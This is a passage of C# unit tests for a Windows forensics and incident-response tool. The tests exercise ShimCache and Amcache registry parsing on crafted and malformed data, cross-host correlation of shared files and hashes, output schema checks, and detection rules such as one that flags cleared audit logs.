                    if (mode == 4) Array.Copy(BitConverter.GetBytes(uint.MaxValue), 0, bad, 4, 4);
                    if (mode == 5) Array.Resize(ref bad, 7);
                    var malformed = ShimCacheParser.ParseValueBytesForTest("AppCompatCache", bad);
                    // A malformed table is never read as structured; the byte scan still returns its rows or placeholder.
                    if (malformed.Entries.Count == 0) return false;
                    if (mode != 5 && !malformed.Entries.Any(e => e.Path.StartsWith(@"C:\Windows\a.exe", StringComparison.Ordinal))) return false;
                    if (mode == 5 && !malformed.Entries.Any(e => e.ParserNote.Contains("did not find reliable"))) return false;
                    if (malformed.Entries.Any(e => e.ParserNote.StartsWith("Structured "))) return false;
                }
            }
            byte[] crafted = new byte[210];
            BitConverter.GetBytes(0xBADC0FEEu).CopyTo(crafted, 0);
            BitConverter.GetBytes(1u).CopyTo(crafted, 4);
            BitConverter.GetBytes((ushort)16).CopyTo(crafted, 128);
            BitConverter.GetBytes((ushort)18).CopyTo(crafted, 130);
            BitConverter.GetBytes(160u).CopyTo(crafted, 132);
            BitConverter.GetBytes(192L).CopyTo(crafted, 136);
            Encoding.Unicode.GetBytes(@"C:\a.exe").CopyTo(crafted, 160);
            Encoding.Unicode.GetBytes(@"C:\b.exe").CopyTo(crafted, 192);
            var collision = ShimCacheParser.ParseValueBytesForTest("AppCompatCache", crafted);
            if (collision.FallbackUsed || collision.Entries.Count != 1 ||
                collision.Entries[0].Path != @"C:\a.exe") return false;
            BitConverter.GetBytes(0u).CopyTo(crafted, 4);
            var empty = ShimCacheParser.ParseValueBytesForTest("AppCompatCache", crafted);
            if (!empty.ParserNotes.Contains("legacy ShimCache header with no entries") ||
                !empty.Entries.Any(e => e.Path == @"C:\a.exe")) return false;
            BitConverter.GetBytes(1u).CopyTo(crafted, 4);
            Encoding.Unicode.GetBytes("        ").CopyTo(crafted, 160);
            var blank = ShimCacheParser.ParseValueBytesForTest("AppCompatCache", crafted);
            if (blank.Entries.Any(e => e.ParserNote.StartsWith("Structured ")) ||
                !blank.Entries.Any(e => e.Path == @"C:\b.exe" && e.LastModifiedTime == "")) return false;
            byte[] mixed = BuildLegacyShimValue(true, false);
            int firstOffset = (int)BitConverter.ToUInt32(mixed, 132);
            int firstLength = BitConverter.ToUInt16(mixed, 128);
            Array.Clear(mixed, firstOffset, firstLength);
            var skipped = ShimCacheParser.ParseValueBytesForTest("AppCompatCache", mixed);
            if (skipped.FallbackUsed || skipped.Entries.Count != 2 || skipped.Entries[0].EntryIndex != 2) return false;
            var heuristic = ShimCacheParser.ParseValueBytesForTest("AppCompatCache",
                Encoding.Unicode.GetBytes(@"\??\C:\Windows\x.exe" + "\0"));
            return heuristic.Entries.Any(e => e.Path == @"C:\Windows\x.exe");
        }

        private static bool ShimCache_structured_win10_entry_recovers_path_and_filetime()
        {
            var when = new DateTime(2025, 3, 14, 9, 30, 0, DateTimeKind.Utc);
            byte[] value = BuildWin10ShimValue(@"C:\Windows\System32\evil.exe", when);
            var r = ShimCacheParser.ParseValueBytesForTest("AppCompatCache", value);
            if (r.Entries.Count != 1) return false;
            var e = r.Entries[0];
            return string.Equals(e.Path, @"C:\Windows\System32\evil.exe", StringComparison.Ordinal)
                && string.Equals(e.FileName, "evil.exe", StringComparison.Ordinal)
                && string.Equals(e.LastModifiedTime, "2025-03-14T09:30:00.0000000Z", StringComparison.Ordinal);
        }

        // Write a minimal artifact folder: system_info.txt (hostname) + mft_preview.csv with one row for
        // `path`, so LoadCaseFromFolder + BuildFromCase yield a single MFT Path-entity fact.
        private static void WriteMiniCaseFolder(string dir, string hostname, string path)
        {
            Directory.CreateDirectory(dir);
            File.WriteAllText(Path.Combine(dir, IR_Collect.ArtifactNames.SystemInfoTxt), "Hostname: " + hostname + "\r\n", Encoding.UTF8);
            var csv = new StringBuilder();
            csv.AppendLine("RecordNumber,InUse,IsDir,FileName,FullPath,Size,StdCreated,StdModified,StdMftModified,StdAccessed,FnCreated,FnModified,FnMftModified,FnAccessed");
            string name = System.IO.Path.GetFileName(path);
            csv.AppendLine("7,True,False," + name + "," + path + ",2048,2025-02-01 12:00:00,2025-02-01 12:00:00,2025-02-01 12:00:00,2025-02-01 12:00:00,,,,");
            File.WriteAllText(Path.Combine(dir, IR_Collect.ArtifactNames.MftPreviewCsv), csv.ToString(), Encoding.UTF8);
        }

        // Phase 3.2: two hosts that each touched the same file path must surface that path as a cross-host
        // shared entity, and the report must serialize to the correlation_v1 schema.
        private static bool CorrelateCli_finds_shared_entity_across_two_folders()
        {
            string a = Path.Combine(Path.GetTempPath(), "ircol_corrA_" + Guid.NewGuid().ToString("N"));
            string b = Path.Combine(Path.GetTempPath(), "ircol_corrB_" + Guid.NewGuid().ToString("N"));
            try
            {
                const string shared = "C:\\Temp\\shared_evil.exe";
                WriteMiniCaseFolder(a, "HOSTA", shared);
                WriteMiniCaseFolder(b, "HOSTB", shared);

                var ca = IR_Collect.Analysis.CaseManager.LoadCaseFromFolder(a);
                ca.FactStore = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(ca);
                var cb = IR_Collect.Analysis.CaseManager.LoadCaseFromFolder(b);
                cb.FactStore = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(cb);

                var report = IR_Collect.Analysis.CorrelationCli.BuildReport(
                    new[] { ca, cb }, new[] { "Path" }, null);
                if (report == null || report.HostCount != 2) return false;

                var hit = report.SharedEntities.FirstOrDefault(s =>
                    s.Value != null && s.Value.IndexOf("shared_evil.exe", StringComparison.OrdinalIgnoreCase) >= 0);
                if (hit == null) return false;
                if (hit.HostCount != 2) return false;
                if (!(hit.Hosts.Contains("HOSTA") && hit.Hosts.Contains("HOSTB"))) return false;

                string json = IR_Collect.Analysis.CorrelationExport.Serialize(report);
                return !string.IsNullOrEmpty(json)
                    && json.IndexOf("correlation_v1", StringComparison.Ordinal) >= 0
                    && json.IndexOf("shared_evil.exe", StringComparison.Ordinal) >= 0;
            }
            catch
            {
                return false;
            }
            finally
            {
                try { if (Directory.Exists(a)) Directory.Delete(a, true); } catch { }
                try { if (Directory.Exists(b)) Directory.Delete(b, true); } catch { }
            }
        }

        // Drift guard: generated correlation_v1 / graph_v1 / diff_v1 JSON must contain every field the published
        // JSON Schema files (docs/schemas/) mark as required, so the documented contract can't silently
        // diverge from the code.
        private static bool OutputSchemas_required_fields_present_in_generated_json()
        {
            try
            {
                var corr = IR_Collect.Analysis.CorrelationCli.BuildReport(new IR_Collect.Analysis.CaseData[0], new[] { "Path" }, null);
                string cj = IR_Collect.Analysis.CorrelationExport.Serialize(corr);
                string[] corrReq = { "export_schema", "generated_at", "tool_name", "tool_version", "host_count", "hosts", "shared_entities", "temporal_correlations" };
                foreach (string field in corrReq)
                    if (cj.IndexOf("\"" + field + "\"", StringComparison.Ordinal) < 0) return false;
                if (cj.IndexOf("\"correlation_v1\"", StringComparison.Ordinal) < 0) return false;

                var g = IR_Collect.Analysis.GraphCli.BuildGraph(new IR_Collect.Analysis.CaseData[0], "Path", "x", 1, null);
                string gj = IR_Collect.Analysis.GraphCli.Serialize(g);
                string[] graphReq = { "export_schema", "generated_at", "tool_name", "tool_version", "seed_type", "seed_value", "max_depth", "host_count", "node_count", "edge_count", "nodes", "edges" };
                foreach (string field in graphReq)
                    if (gj.IndexOf("\"" + field + "\"", StringComparison.Ordinal) < 0) return false;
                if (gj.IndexOf("\"graph_v1\"", StringComparison.Ordinal) < 0) return false;

                CaseData baseline = CreateDiffCase("schema-baseline");
                CaseData target = CreateDiffCase("schema-target");
                string dj = DiffExport.Serialize(DiffBuilder.Build(baseline, target));
                string[] diffReq = { "diff_schema", "generated_at", "tool_name", "tool_version", "analysis_mode", "baseline_ref", "target_ref", "change_count", "changes_truncated", "max_changes", "changes" };
                foreach (string field in diffReq)
                    if (dj.IndexOf("\"" + field + "\"", StringComparison.Ordinal) < 0) return false;
                if (dj.IndexOf("\"diff_v1\"", StringComparison.Ordinal) < 0) return false;

                string sj = SummaryExport.Serialize(new SummaryPayload
                {
                    ExportSchema = "summary_v3",
                    FactStoreBuildMode = "Incremental",
                    FactStoreBuildGeneratedAt = DateTime.UtcNow.ToString("o"),
                    FactStoreBuildDetail = "test",
                    CollectionCoverage = new CollectionCoverageReport
                    {
                        CollectionModeProfile = CollectionModeProfileHelper.ForensicStrict,
                        OperatorAcknowledgedRisks = true,
                        OutputTargetClass = CollectionImpactPolicy.OutputSystemDisk,
                        RestrictedSteps = new List<string> { CollectionImpactPolicy.DeepScanStep },
                        SkippedByProfile = new List<string> { CollectionImpactPolicy.MemoryAcquisitionStep }
                    },
                    FactStoreBuildInputs = new List<FactStoreInputFingerprint>
                    {
                        new FactStoreInputFingerprint
                        {
                            RelativePath = "evidence/Process.csv",
                            Size = 1,
                            MtimeUtc = DateTime.UtcNow.ToString("o"),
                            Sha256 = new string('a', 64),
                            NormalizerName = "Process"
                        }
                    }
                });
                string[] summaryBuildFields = {
                    "fact_store_build_mode", "fact_store_build_generated_at", "fact_store_build_detail",
                    "fact_store_build_inputs", "relative_path", "normalizer_name",
                    "operator_acknowledged_risks", "restricted_steps", "skipped_by_profile", "output_target_class"
                };
                foreach (string field in summaryBuildFields)
                    if (sj.IndexOf("\"" + field + "\"", StringComparison.Ordinal) < 0) return false;
                return true;
            }
            catch
            {
                return false;
            }
        }

        // Integration + drift guard for the committed teaching sample (docs/sample-case/). Loading the two
        // synthetic hosts through the real analysis pipeline must trip exactly the documented Guided Hunt
        // rules, and the shared malicious-binary SHA-1 must surface as a cross-host correlation. Keeps
        // docs/DEMO.md honest as the rules and normalizers evolve. Skips (passes) if the committed folder
        // cannot be located on disk (e.g. running from a release-only directory), mirroring FixtureCorpus.
        private static bool GuidedHunt_demo_case_trips_expected_rules()
        {
            try
            {
                bool inRepoCheckout;
                string sampleRoot = LocateSampleCaseRoot(out inRepoCheckout);
                if (string.IsNullOrEmpty(sampleRoot))
                    return !inRepoCheckout; // a source checkout must ship the sample; elsewhere nothing to guard

                string wkstn = Path.Combine(sampleRoot, "WKSTN-07");
                string srv = Path.Combine(sampleRoot, "FILE-SRV01");

                var cw = IR_Collect.Analysis.CaseManager.LoadCaseFromFolder(wkstn);
                cw.FactStore = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(cw);
                var wkstnRules = RuleIdSet(IR_Collect.Analysis.GuidedHuntPack.Evaluate(cw, true));
                foreach (string id in new[] { "GH-EXEC-SUSPATH-001", "GH-AUTORUN-001", "GH-SMB-001", "GH-LOGCLEAR-001" })
                    if (wkstnRules.Count != 4 || !wkstnRules.Contains(id)) return false;

                var cs = IR_Collect.Analysis.CaseManager.LoadCaseFromFolder(srv);
                cs.FactStore = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(cs);
                var srvRules = RuleIdSet(IR_Collect.Analysis.GuidedHuntPack.Evaluate(cs, true));
                foreach (string id in new[] { "GH-EXEC-SUSPATH-001", "GH-LOGCLEAR-001" })
                    if (srvRules.Count != 2 || !srvRules.Contains(id)) return false;

                // The dropped binary's SHA-1 must tie the two hosts together as a shared entity.
                const string sharedHash = "a94a8fe5ccb19ba61c4c0873d391e987982fbbd3";
                var report = IR_Collect.Analysis.CorrelationCli.BuildReport(
                    new[] { cw, cs }, new[] { "Hash" }, null);
                if (report == null || report.HostCount != 2) return false;
                var hit = report.SharedEntities.FirstOrDefault(s =>
                    s.Value != null && string.Equals(s.Value, sharedHash, StringComparison.OrdinalIgnoreCase));
                if (hit == null || hit.HostCount != 2) return false;
                return hit.Hosts.Contains("WKSTN-07") && hit.Hosts.Contains("FILE-SRV01");
            }
            catch
            {
                return false;
            }
        }

        private static HashSet<string> RuleIdSet(IR_Collect.Analysis.GuidedHuntResult r)
        {
            var set = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            if (r != null && r.RuleMatches != null)
                foreach (var m in r.RuleMatches)
                    if (m != null && !string.IsNullOrEmpty(m.Id)) set.Add(m.Id);
            return set;
        }

        // Walk up from the current directory and the executable directory looking for the committed sample
        // case. The review EXE runs from %TEMP%, so the executable directory alone never reaches the repo;
        // run_review_regression.bat sets the current directory to the repo root. inRepoCheckout is true when
        // a start directory (or a parent) holds build_common.rsp, i.e. the test runs from a source checkout
        // where the committed sample must exist.
        private static string LocateSampleCaseRoot(out bool inRepoCheckout)
        {
            inRepoCheckout = false;
            var starts = new List<string>();
            try { starts.Add(Environment.CurrentDirectory); } catch { /* best-effort */ }
            try { starts.Add(AppDomain.CurrentDomain.BaseDirectory); } catch { /* best-effort */ }
            foreach (string start in starts)
            {
                try
                {
                    var dir = new DirectoryInfo(start);
                    for (int i = 0; i < 8 && dir != null; i++)
                    {
                        if (File.Exists(Path.Combine(dir.FullName, "build_common.rsp"))) inRepoCheckout = true;
                        string candidate = Path.Combine(dir.FullName, Path.Combine("docs", "sample-case"));
                        if (File.Exists(Path.Combine(candidate, "WKSTN-07", IR_Collect.ArtifactNames.SystemInfoTxt)))
                            return candidate;
                        dir = dir.Parent;
                    }
                }
                catch { /* best-effort: try the next start directory */ }
            }
            return null;
        }

        // Guided Hunt: a Security 1102 (audit log cleared) fact raises the log-clearing rule (T1070.001);
        // a normal logon event (4624) must not.
        private static bool GuidedHunt_flags_event_log_cleared()
        {
            try
            {
                var store = new IR_Collect.Analysis.Correlation.FactStore();
                var clear = new IR_Collect.Analysis.Correlation.Fact("EventLog_Security_0", DateTime.UtcNow, "EventLog:Security", "LogCleared");
                clear.AddEntity("EventId", "1102");
                var logon = new IR_Collect.Analysis.Correlation.Fact("EventLog_Security_1", DateTime.UtcNow, "EventLog:Security", "Logon");
                logon.AddEntity("EventId", "4624");
                store.AppendFacts(new[] { clear, logon });

                var c = new IR_Collect.Analysis.CaseData();
                c.FactStore = store;
                var res = IR_Collect.Analysis.GuidedHuntPack.Evaluate(c, true);

                var m = res.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-LOGCLEAR-001", StringComparison.Ordinal));
                return m != null && string.Equals(m.AttackTechniqueId, "T1070.001", StringComparison.Ordinal)
                    && m.FactIds.Contains("EventLog_Security_0") && !m.FactIds.Contains("EventLog_Security_1");
            }
            catch
            {
                return false;
            }
        }

        private static bool CheckOfflineAmcache(string scenario)
        {
            string dir = CreateTempDir("IRCollectAmcache_");
            int attempts = 0;
            ShimCacheParser.FailRegForTest = () => attempts++;
            try
            {
                string path = Path.Combine(dir, "Amcache.hve");
                var builder = new SyntheticRegfBuilder();
                bool legacy = scenario == "legacy";
                string program = legacy ? @"Root\Programs" : @"Root\InventoryApplication";
                string file = legacy ? @"Root\File" : @"Root\InventoryApplicationFile";
                string hash = new string('a', 40);
                const string multiline = "Tool\r\nHKEY_USERS\\Test\\Root\\InventoryApplication\\fake\r\n    Name    REG_SZ    x";
                var name = SyntheticRegfValue.Sz("Name", scenario == "parity" ? multiline + "\0Hidden" : "Tool");
                if (scenario == "cleanup")
                {
                    var parsed = new AmcacheParseResult();
                    parsed.OperationalNotes.Add("copy retained");
                    var printed = new List<string>();
                    var logged = new List<string>();
                    return IR_Collect.Collectors.ExecutionArtifactCollector.ReportAmcacheNotes(parsed, printed.Add, logged.Add)
                        && printed.Single().Contains("copy retained") && logged.Single().Contains("copy retained");
                }
                if (scenario == "depth")
                    foreach (string suffix in new[] { @"\a\b\c\d", @"\a\b\c\e" })
                        builder.Root.EnsurePath(program + suffix).AddValue(name);
                // REGF caps each component at 255, so three levels cannot reach this guard.
                if (scenario == "path")
                    return AmcacheParser.FitsChildPath(768, 255) && !AmcacheParser.FitsChildPath(769, 255);
                if (scenario == "types")
                    foreach (int type in new[] { 0, 6, 8, 99 })
                    {
                        var v = SyntheticRegfValue.Binary("Name", new byte[] { 1 });
                        v.Type = (IR_Collect.Utils.Regf.RegfValueType)type;
                        builder.Root.EnsurePath(program + "\\other" + type).AddValue(v);
                    }
                if (scenario == "hex")
                {
                    builder.Root.EnsurePath(program).AddValue(SyntheticRegfValue.Binary("Name", new byte[] { 1, 2 }));
                    AmcacheParser.OutputForTest = 3;
                }
                if (scenario == "names") AmcacheParser.PathsForTest = program.Length + 9;
                if (scenario == "unsupported")
                {
                    var unknown = SyntheticRegfValue.Sz("Unsupported", "");
                    unknown.Type = (IR_Collect.Utils.Regf.RegfValueType)99;
                    builder.Root.EnsurePath(program).AddValue(unknown);
                    builder.Root.EnsurePath(program).AddValue(SyntheticRegfValue.Sz("Name", "Visible"));
                    AmcacheParser.PathsForTest = program.Length * 2 + 4;
                }
                if (scenario == "work") AmcacheParser.WorkForTest = 4;
                if (scenario == "parity") AmcacheParser.OutputForTest = 200;
                bool blocked = new[] { "bigdata", "manyvalues", "manykeys", "totaldata", "longnames", "link", "work", "badchild", "badvalue", "duplicate" }.Contains(scenario);
                bool enumerated = false;
                bool mountedOnly = scenario == "dupchild" || scenario == "mountthrow";
                bool queryTest = mountedOnly || blocked || scenario == "emptyquery" || scenario == "queryfail" || scenario == "overflow" || scenario == "missing";
                if (queryTest || scenario == "parity")
                {
                    ShimCacheParser.FailRegForTest = null;
                    AmcacheParser.OpenForTest = key =>
                    {
                        if (scenario == "missing" && key != @"Root\Programs") return null;
                        attempts++;
                        var values = new Dictionary<string, object>();
                        string[] children = new string[0];
                        if (mountedOnly)
                        {
                            if (key == program) children = scenario == "dupchild" ? new[] { "item", "ITEM" } : new[] { "one", "bad", "two" };
                            else if (key == program + @"\bad") throw new IOException("child open failed");
                            else if (key == file) children = new[] { "item" };
                            else if (key == file + @"\item") values.Add("LowerCaseLongPath", @"c:\tool.exe");
                            else values.Add("Name", "Child");
                        }
                        else if (scenario == "duplicate")
                        {
                            if (attempts > 1) return null;
                            values.Add("Name", "First");
                            values.Add("NAME", "Last");
                        }
                        else if (scenario == "parity")
                        {
                            if (key == program) children = new[] { "parent" };
                            else if (key == program + @"\parent") children = new[] { "leaf" };
                            else if (key == program + @"\parent\leaf")
                            {
                                values.Add("Name", multiline + "\0Hidden");
                                values.Add("SymbolicLinkValue", "ordinary");
                                values.Add("Publisher", "%TEMP%\0Hidden");
                                values.Add("ProductName", new[] { "one", "two" });
                                values.Add("Version", 15);
                                values.Add("InstallDate", 0x100000001L);
                                values.Add("ProgramId", new byte[] { 0, 255 });
                            }
                            else if (key == file) children = new[] { "item" };
                            else if (key == file + @"\item")
                            {
                                values.Add("FileId", "0000" + hash);
                                values.Add("LowerCaseLongPath", @"c:\tool.exe");
                            }
                            else throw new IOException("Unexpected path");
                        }
                        else if (scenario != "emptyquery")
                        {
                            if (attempts == 1) values.Add("Name", "Mounted");
                            else if (blocked)
                            {
                                Func<string[]> forbidden = () => { enumerated = true; throw new IOException(); };
                                if (scenario == "work") return new AmcacheParser.MountedKey {
                                    Values = 5, NameAt = (i, cap) => i == 0 ? "" : forbidden()[0],
                                    Query = n => new AmcacheParser.ValueInfo { Type = 99 }, Children = forbidden };
                                if (scenario == "badchild") return new AmcacheParser.MountedKey {
                                    SubKeys = 2, Children = () => new[] { "a\0b", @"a\b" } };
                                if (scenario == "badvalue") return new AmcacheParser.MountedKey {
                                    Values = 1, NameAt = (i, cap) => "a\0b", Children = () => children,
                                    Query = n => { forbidden(); return new AmcacheParser.ValueInfo(); } };
                                return new AmcacheParser.MountedKey {
                                    LinkType = scenario == "link" ? 6u : 0u, Children = forbidden,
                                    NameAt = (i, capacity) => scenario == "longnames" && capacity == 16384 ? null : "v" + i,
                                    Query = n => new AmcacheParser.ValueInfo { Type = 3,
                                        Size = scenario == "bigdata" ? 1048577u : 1048576u },
                                    Read = (n, info) => scenario == "totaldata" && n != "v8" ? (object)new byte[0] : forbidden(),
                                    Values = scenario == "manyvalues" ? 16385u : scenario == "totaldata" ? 9u : 1u,
                                    SubKeys = scenario == "manykeys" ? 100001u : 0u
                                };
                            }
                            else if (scenario == "overflow") children = new[] { new string('x', 1024) };
                            else throw new IOException("Access denied");
                        }
                        return new AmcacheParser.MountedKey {
                            SubKeys = (uint)children.Length, Values = (uint)values.Count,
                            MaxChild = (uint)children.Select(c => c.Length).DefaultIfEmpty().Max(),
                            Children = () => children, NameAt = (i, capacity) => values.Keys.ElementAt((int)i),
                            LinkType = values.ContainsKey("SymbolicLinkValue") ? 1u : 0u,
                            Read = (n, info) => values[n],
                            Query = n => new AmcacheParser.ValueInfo { Size = values[n] is string ? (uint)(2 + 2 * ((string)values[n]).Length) : 0u,
                                Type = (uint)(n == "Publisher" ? RegistryValueKind.ExpandString :
                                values[n] is int ? RegistryValueKind.DWord : values[n] is long ? RegistryValueKind.QWord :
                                values[n] is byte[] ? RegistryValueKind.Binary : values[n] is string[] ?
                                RegistryValueKind.MultiString : RegistryValueKind.String) }
                        };
                    };
                    ShimCacheParser.ConfigureRegForTest = psi =>
                    {
                        psi.FileName = Path.Combine(Environment.SystemDirectory, "cmd.exe");
                        psi.Arguments = "/d /c exit /b 0";
                        return 5000;
                    };
                }
                if (scenario == "siblings")
                {
                    AmcacheParser.KeyLimitForTest = 3;
                    for (int i = 0; i < 3; i++)
                        builder.Root.EnsurePath(program + "\\s" + i).AddValue(SyntheticRegfValue.Sz("Name", "Sibling" + i));
                }
                if (scenario == "partial" || scenario == "skipped") AmcacheParser.MountForTest = mounted =>
                {
                    attempts++;
                    mounted.Programs.Add(new AmcacheProgramRecord { ProgramName = "Partial" });
                    mounted.Incomplete = scenario == "partial";
                    mounted.LogsSkipped = scenario == "skipped";
                    mounted.ParserNotes.Add("branch present but empty");
                    if (mounted.LogsSkipped) mounted.ParserNotes.Add(OfflineHiveCopy.LogSkippedPrefix + "test");
                    return mounted;
                };
                if (scenario != "absent" && scenario != "siblings")
                {
                    var leaf = builder.Root.EnsurePath(program + @"\parent\leaf");
                    leaf.AddValue(name);
                    if (scenario == "parity") leaf.AddValue(SyntheticRegfValue.Sz("SymbolicLinkValue", "ordinary"));
                    leaf.AddValue(SyntheticRegfValue.ExpandSz("Publisher", "%TEMP%\0Hidden"));
                    leaf.AddValue(SyntheticRegfValue.MultiSz("ProductName", "one", "two"));
                    leaf.AddValue(SyntheticRegfValue.Dword("Version", 15));
                    leaf.AddValue(SyntheticRegfValue.Qword("InstallDate", 0x100000001UL));
                    leaf.AddValue(SyntheticRegfValue.Binary("ProgramId", new byte[] { 0, 255 }));
                    var item = builder.Root.EnsurePath(file + @"\item");
                    item.AddValue(SyntheticRegfValue.Sz("FileId", "0000" + hash));
                    item.AddValue(SyntheticRegfValue.Sz("LowerCaseLongPath", @"c:\tool.exe"));
                }
                bool regLimit = scenario == "regcount" || scenario == "regsize" || scenario == "regtotal";
                if (regLimit)
                {
                    var extra = builder.Root.EnsurePath(file + @"\z");
                    int count = scenario == "regcount" ? 16385 : scenario == "regtotal" ? 9 : 1;
                    var payload = new byte[scenario == "regcount" ? 1 : scenario == "regsize" ? 1048577 : 1048576];
                    for (int i = 0; i < count; i++)
                        extra.AddValue(SyntheticRegfValue.Binary("v" + i, payload));
                }
                if (scenario == "replay" || scenario == "recovery" || scenario == "partial" || scenario == "skipped" || queryTest || scenario == "dirtycap")
                {
                    builder.PrimarySequence = 11;
                    builder.SecondarySequence = 10;
                    if (scenario == "replay")
                    {
                        var after = builder.Build();
                        name.Data = SyntheticRegfValue.Sz("Name", "Gone").Data;
                        var entry = SyntheticRegfLogBuilder.DiffHivesToEntry(10, builder.Build(), after);
                        File.WriteAllBytes(path + ".LOG1", SyntheticRegfLogBuilder.BuildNewFormatLog(10, entry));
                    }
                    else File.WriteAllBytes(path + ".LOG1", SyntheticRegfLogBuilder.BuildOldFormatLog(10, 1, true));
                }
                bool broken = scenario == "readerfail" || scenario == "readerempty" || scenario == "limitthrow";
                if (scenario == "readerempty") AmcacheParser.MountForTest = mounted => { attempts++; return mounted; };
                if (scenario == "limitthrow")
                {
                    AmcacheParser.KeyLimitForTest = 3;
                    builder.Root.EnsurePath(file + @"\second");
                    builder.Root.EnsurePath(file + @"\third");
                }
                bool invalidChild = scenario == "slashchild" || scenario == "nulchild" || scenario == "emptychild";
                if (invalidChild)
                    builder.Root.EnsurePath(file).AddSubkey(scenario == "slashchild" ? @"a\b" : scenario == "nulchild" ? "a\0b" : "")
                        .AddValue(SyntheticRegfValue.Sz("LowerCaseLongPath", "bad.exe"));
                if (scenario == "dupvalue")
                    builder.Root.EnsurePath(program + @"\parent\leaf").AddValue(SyntheticRegfValue.Sz("NAME", "Last"));
                if (scenario == "offdup")
                    builder.Root.EnsurePath(file).AddSubkey("ITEM").AddValue(SyntheticRegfValue.Sz("LowerCaseLongPath", "bad.exe"));
                if (scenario == "failurecap")
                {
                    var group = builder.Root.EnsurePath(file + @"\group");
                    for (int i = 0; i < 80; i++) group.AddSubkey("bad" + i);
                    builder.Root.EnsurePath(file + @"\after").AddValue(SyntheticRegfValue.Sz("LowerCaseLongPath", "after.exe"));
                }
                var damaged = scenario == "badsibling" ? builder.Root.EnsurePath(file + @"\broken") :
                    scenario == "programthrow" ? builder.Root.EnsurePath(program + @"\parent") :
                    scenario == "samebranch" ? builder.Root.EnsurePath(file + @"\item\broken") : null;
                if (scenario == "badsibling")
                    builder.Root.EnsurePath(file + @"\after").AddValue(SyntheticRegfValue.Sz("LowerCaseLongPath", "after.exe"));
                var bytes = builder.Build();
                if (scenario == "failurecap")
                    for (int i = 0; i < 80; i++)
                        bytes[4100 + (int)builder.Root.EnsurePath(file + @"\group\bad" + i).WrittenOffset] = 0;
                if (damaged != null) bytes[4100 + (int)damaged.WrittenOffset] = 0;
                if (broken) bytes[4100 + (int)builder.Root.EnsurePath(file + @"\item").WrittenOffset] = 0;
                if (scenario == "corrupt")
                    BitConverter.GetBytes(uint.MaxValue).CopyTo(bytes, 4100 + (int)builder.Root.EnsurePath(program).WrittenOffset + 0x1c);
                File.WriteAllBytes(path, mountedOnly || scenario == "garbage" ? new byte[10] : bytes);
                if (scenario == "junction")
                {
                    string link = dir + "_link";
                    if (!TryRunMklink("/J \"" + link + "\" \"" + dir + "\"")) return false;
                    try
                    {
                        var refused = AmcacheParser.ParseHive(Path.Combine(link, "Amcache.hve"));
                        return attempts == 0 && refused.Failed && refused.ParserNotes.Single().StartsWith("Hive not read: ");
                    }
                    finally { Directory.Delete(link); }
                }
                if (scenario == "idx")
                {
                    Directory.CreateDirectory(path + ".idx");
                    var notes = new List<string>();
                    var copy = OfflineHiveCopy.Create(path, notes);
                    if (copy == null) return false;
                    try { if (copy.LogsSkipped || notes.Any(n => n.StartsWith(OfflineHiveCopy.LogSkippedPrefix))) return false; }
                    finally { copy.Cleanup(false, notes); }
                }
                if (scenario == "cap" || scenario == "dirtycap") AmcacheParser.KeyLimitForTest = 1;
                var result = AmcacheParser.ParseHive(path);
                if (invalidChild) return attempts == 0 && result.Incomplete && result.Files.Count == 1;
                if (scenario == "dupvalue") return result.Files.Count == 1 && attempts == 0 && result.Incomplete && result.Programs.Single().ProgramName == "Tool";
                if (scenario == "offdup") return attempts == 0 && result.Incomplete && result.Files.Single().RegistryKey == file + @"\item";
                if (scenario == "mountthrow") return result.Incomplete && result.Programs.Count == 2 &&
                    result.Files.Single().RegistryKey == file + @"\item" &&
                    result.ParserNotes.Any(n => n.Contains("child open failed"));
                if (scenario == "failurecap") return result.Incomplete && result.RecoveryFailed && attempts == 1 &&
                    result.Files.Single().RegistryKey == file + @"\item" && result.ParserNotes.Any(n => n.Contains("Unreadable Amcache subkey"));
                if (scenario == "dupchild") return attempts == 4 && result.Files.Single().RegistryKey == file + @"\item" && result.Incomplete &&
                    result.Programs.Single().RegistryKey == program + @"\item" && result.ParserNotes.Any(n => n.Contains("duplicate"));
                if (damaged != null) return result.Files.Count == (scenario == "badsibling" ? 2 : 1) && result.Incomplete && attempts == 1 &&
                    result.RecoveryFailed && !result.DirtyReplayFailed && result.ParserNotes.Any(n => n.Contains("Unreadable Amcache subkey"));
                if (broken) return result.Programs.Single().ProgramName == "Tool" && result.Incomplete &&
                    (scenario == "limitthrow" ? attempts == 0 && result.ParserNotes.Any(n => n.Contains("Unreadable Amcache subkey")) : attempts == 1 && result.RecoveryFailed &&
                    result.ParserNotes.Any(n => n.Contains("Unreadable Amcache subkey")));
                if (scenario == "unsupported") return attempts == 0 && result.Incomplete && result.Programs.Count == 0;
                if (regLimit) return attempts == 0 && result.Incomplete && result.Files.Count == 1 &&
                    result.Programs.Single().ProgramName == "Tool" && result.ParserNotes.Any(n => n.Contains("limit"));
                if (scenario == "parity")
                {
                    File.WriteAllBytes(path, new byte[10]);
                    var other = AmcacheParser.ParseHive(path);
                    return attempts == 5 && !result.Failed && !other.Failed &&
                        other.Programs.Single().ProgramName == EventLogDataHelper.SanitizeSingleLine(multiline) &&
                        typeof(AmcacheProgramRecord).GetProperties().All(prop =>
                            object.Equals(prop.GetValue(result.Programs.Single()), prop.GetValue(other.Programs.Single()))) &&
                        typeof(AmcacheFileRecord).GetProperties().All(prop =>
                            object.Equals(prop.GetValue(result.Files.Single()), prop.GetValue(other.Files.Single())));
                }
                if (scenario == "depth" || scenario == "skipped")
                {
                    var warnings = new List<string>();
                    RawArtifactCsvDeriver.DeriveInto(dir, warnings);
                    if (!warnings.Any(w => w.Contains(scenario == "depth" ? "skipped subtrees: 2" :
                        OfflineHiveCopy.LogSkippedPrefix + "test"))) return false;
                }
                if (scenario == "siblings") return result.Incomplete && result.Programs.Count == 2 && result.ParserNotes.Single().Contains("limit");
                if (scenario == "emptyquery") return attempts == 2 && result.RecoveryFailed &&
                    result.ParserNotes.Any(n => n.StartsWith("reg load recovery failed: Amcache branch present but empty"));
                if (scenario == "missing") return attempts == 1 && !result.RecoveryFailed && result.Programs.Single().ProgramName == "Mounted";
                if (queryTest) return !enumerated && attempts == (scenario == "duplicate" ? 3 : 2) && result.Failed &&
                    IR_Collect.Collectors.ExecutionArtifactCollector.ReportAmcacheNotes(result, n => { }, n => { }) &&
